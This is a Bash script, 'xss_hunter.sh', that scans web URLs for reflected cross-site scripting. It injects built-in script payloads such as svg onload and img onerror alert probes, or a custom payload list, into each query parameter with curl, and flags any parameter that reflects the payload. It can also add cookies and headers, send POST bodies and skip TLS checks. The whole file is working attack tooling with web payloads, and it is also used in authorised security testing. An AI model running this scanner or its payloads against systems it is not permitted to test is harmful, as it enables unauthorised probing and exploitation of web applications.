#!/usr/bin/env bash

set -euo pipefail

VERSION="1.0.0"

usage() {
  cat <<'USAGE'
xss_hunter.sh - XSS parameter scanner in Bash

Usage:
  xss_hunter.sh -u "https://target.tld/search?q=test" [options]
  xss_hunter.sh -l urls.txt [options]

Required:
  -u, --url URL            Single URL to scan
  -l, --list FILE          File with one URL per line

Options:
  -p, --payloads FILE      Custom payload list (default: built-in payloads)
  -t, --timeout SEC        Request timeout in seconds (default: 10)
  -a, --user-agent UA      Custom user-agent
  -H, --header "K: V"      Extra header (can be used multiple times)
  -c, --cookie "k=v"       Cookie header value
  -o, --output FILE        Save findings to output file
  -v, --verbose            Verbose mode
      --insecure           Skip TLS certificate validation
      --method METHOD      HTTP method (GET/POST, default: GET)
      --post-data DATA     Body for POST requests
      --version            Show version
  -h, --help               Show this help

Examples:
  xss_hunter.sh -u "https://app.tld/page?term=cat&lang=en"
  xss_hunter.sh -l urls.txt -p payloads.txt -o findings.txt
  xss_hunter.sh -u "https://app.tld/login?next=/" --method POST --post-data "user=a&pass=b"
USAGE
}

log() {
  local level="$1"; shift
  printf '[%s] %s\n' "$level" "$*"
}

url_decode() {
  local data="${1//+/ }"
  printf '%b' "${data//%/\\x}"
}

url_encode() {
  local i c out=""
  for ((i=0; i<${#1}; i++)); do
    c="${1:$i:1}"
    case "$c" in
      [a-zA-Z0-9.~_-]) out+="$c" ;;
      *) printf -v out '%s%%%02X' "$out" "'${c}" ;;
    esac
  done
  printf '%s' "$out"
}

replace_query_param() {
  local url="$1" key="$2" value="$3"
  local base query fragment kv pair k v new_query=""

  fragment=""
  if [[ "$url" == *#* ]]; then
    fragment="#${url#*#}"
    url="${url%%#*}"
  fi

  base="$url"
  query=""
  if [[ "$url" == *\?* ]]; then
    base="${url%%\?*}"
    query="${url#*\?}"
  fi

  IFS='&' read -r -a kv <<< "$query"
  for pair in "${kv[@]}"; do
    [[ -z "$pair" ]] && continue
    k="${pair%%=*}"
    v=""
    [[ "$pair" == *=* ]] && v="${pair#*=}"
    if [[ "$(url_decode "$k")" == "$key" ]]; then
      v="$(url_encode "$value")"
    fi
    [[ -n "$new_query" ]] && new_query+="&"
    new_query+="$k=$v"
  done

  printf '%s' "${base}?${new_query}${fragment}"
}

extract_params() {
  local url="$1" query
  [[ "$url" != *\?* ]] && return 0
  query="${url#*\?}"
  query="${query%%#*}"

  local part key
  IFS='&' read -r -a parts <<< "$query"
  for part in "${parts[@]}"; do
    [[ -z "$part" ]] && continue
    key="${part%%=*}"
    key="$(url_decode "$key")"
    [[ -n "$key" ]] && printf '%s\n' "$key"
  done | awk '!seen[$0]++'
}

load_default_payloads() {
  cat <<'PAYLOADS'
"><svg/onload=alert(1)>
'><img src=x onerror=alert(1)>
"><script>alert(1)</script>
PAYLOADS
}

scan_request() {
  local target_url="$1" payload="$2" param="$3"
  local crafted response curl_args=()

  crafted="$(replace_query_param "$target_url" "$param" "$payload")"

  curl_args+=("-sS" "-L" "-m" "$TIMEOUT" "-A" "$USER_AGENT")
  [[ "$INSECURE" -eq 1 ]] && curl_args+=("-k")
  [[ -n "$COOKIE" ]] && curl_args+=("-H" "Cookie: $COOKIE")
  for hdr in "${HEADERS[@]}"; do
    curl_args+=("-H" "$hdr")
  done

  if [[ "$METHOD" == "POST" ]]; then
    curl_args+=("-X" "POST" "$crafted")
    [[ -n "$POST_DATA" ]] && curl_args+=("--data" "$POST_DATA")
  else
    curl_args+=("$crafted")
  fi

  response="$(curl "${curl_args[@]}" 2>/dev/null || true)"

  if grep -Fq "$payload" <<< "$response"; then
    printf '[VULN] param=%s payload=%q url=%s\n' "$param" "$payload" "$crafted"
    [[ -n "$OUTPUT_FILE" ]] && printf '[VULN] param=%s payload=%q url=%s\n' "$param" "$payload" "$crafted" >> "$OUTPUT_FILE"
  elif [[ "$VERBOSE" -eq 1 ]]; then
    printf '[INFO] tested param=%s payload=%q\n' "$param" "$payload"
  fi
}

scan_url() {
  local url="$1" param payload
  mapfile -t params < <(extract_params "$url")

  if [[ ${#params[@]} -eq 0 ]]; then
    log WARN "No query parameters in: $url"
    return 0
  fi

  for param in "${params[@]}"; do
    for payload in "${PAYLOADS[@]}"; do
      scan_request "$url" "$payload" "$param"
    done
  done
}

URL=""
URL_LIST=""
PAYLOAD_FILE=""
TIMEOUT=10
USER_AGENT="xss_hunter/$VERSION"
OUTPUT_FILE=""
VERBOSE=0
INSECURE=0
METHOD="GET"
POST_DATA=""
COOKIE=""
declare -a HEADERS=()
declare -a PAYLOADS=()

action="scan"
while [[ $# -gt 0 ]]; do
  case "$1" in
    -u|--url)
      URL="$2"; shift 2 ;;
    -l|--list)
      URL_LIST="$2"; shift 2 ;;
    -p|--payloads)
      PAYLOAD_FILE="$2"; shift 2 ;;
    -t|--timeout)
      TIMEOUT="$2"; shift 2 ;;
    -a|--user-agent)
      USER_AGENT="$2"; shift 2 ;;
    -H|--header)
      HEADERS+=("$2"); shift 2 ;;
    -c|--cookie)
      COOKIE="$2"; shift 2 ;;
    -o|--output)
      OUTPUT_FILE="$2"; shift 2 ;;
    -v|--verbose)
      VERBOSE=1; shift ;;
    --insecure)
      INSECURE=1; shift ;;
    --method)
      METHOD="${2^^}"; shift 2 ;;
    --post-data)
      POST_DATA="$2"; shift 2 ;;
    --version)
      action="version"; shift ;;
    -h|--help)
      action="help"; shift ;;
    *)
      log ERROR "Unknown option: $1"
      usage
      exit 1 ;;
  esac
done

case "$action" in
  help)
    usage; exit 0 ;;
  version)
    echo "$VERSION"; exit 0 ;;
esac

if [[ -z "$URL" && -z "$URL_LIST" ]]; then
  log ERROR "Provide either --url or --list"
  usage
  exit 1
fi

if [[ -n "$URL" && -n "$URL_LIST" ]]; then
  log ERROR "Use only one of --url or --list"
  exit 1
fi

if [[ "$METHOD" != "GET" && "$METHOD" != "POST" ]]; then
  log ERROR "--method must be GET or POST"
  exit 1
fi

if [[ -n "$PAYLOAD_FILE" ]]; then
  if [[ ! -f "$PAYLOAD_FILE" ]]; then
    log ERROR "Payload file not found: $PAYLOAD_FILE"
    exit 1
  fi
  mapfile -t PAYLOADS < <(awk 'NF && $1 !~ /^#/' "$PAYLOAD_FILE")
else
  mapfile -t PAYLOADS < <(load_default_payloads)
fi

if [[ ${#PAYLOADS[@]} -eq 0 ]]; then
  log ERROR "No payloads loaded"
  exit 1
fi

if [[ -n "$OUTPUT_FILE" ]]; then
  : > "$OUTPUT_FILE"
fi

log INFO "Loaded ${#PAYLOADS[@]} payload(s)"

if [[ -n "$URL" ]]; then
  scan_url "$URL"
else
  if [[ ! -f "$URL_LIST" ]]; then
    log ERROR "URL list file not found: $URL_LIST"
    exit 1
  fi
  while IFS= read -r line; do
    [[ -z "$line" || "$line" =~ ^# ]] && continue
    scan_url "$line"
  done < "$URL_LIST"
fi

log INFO "Done"
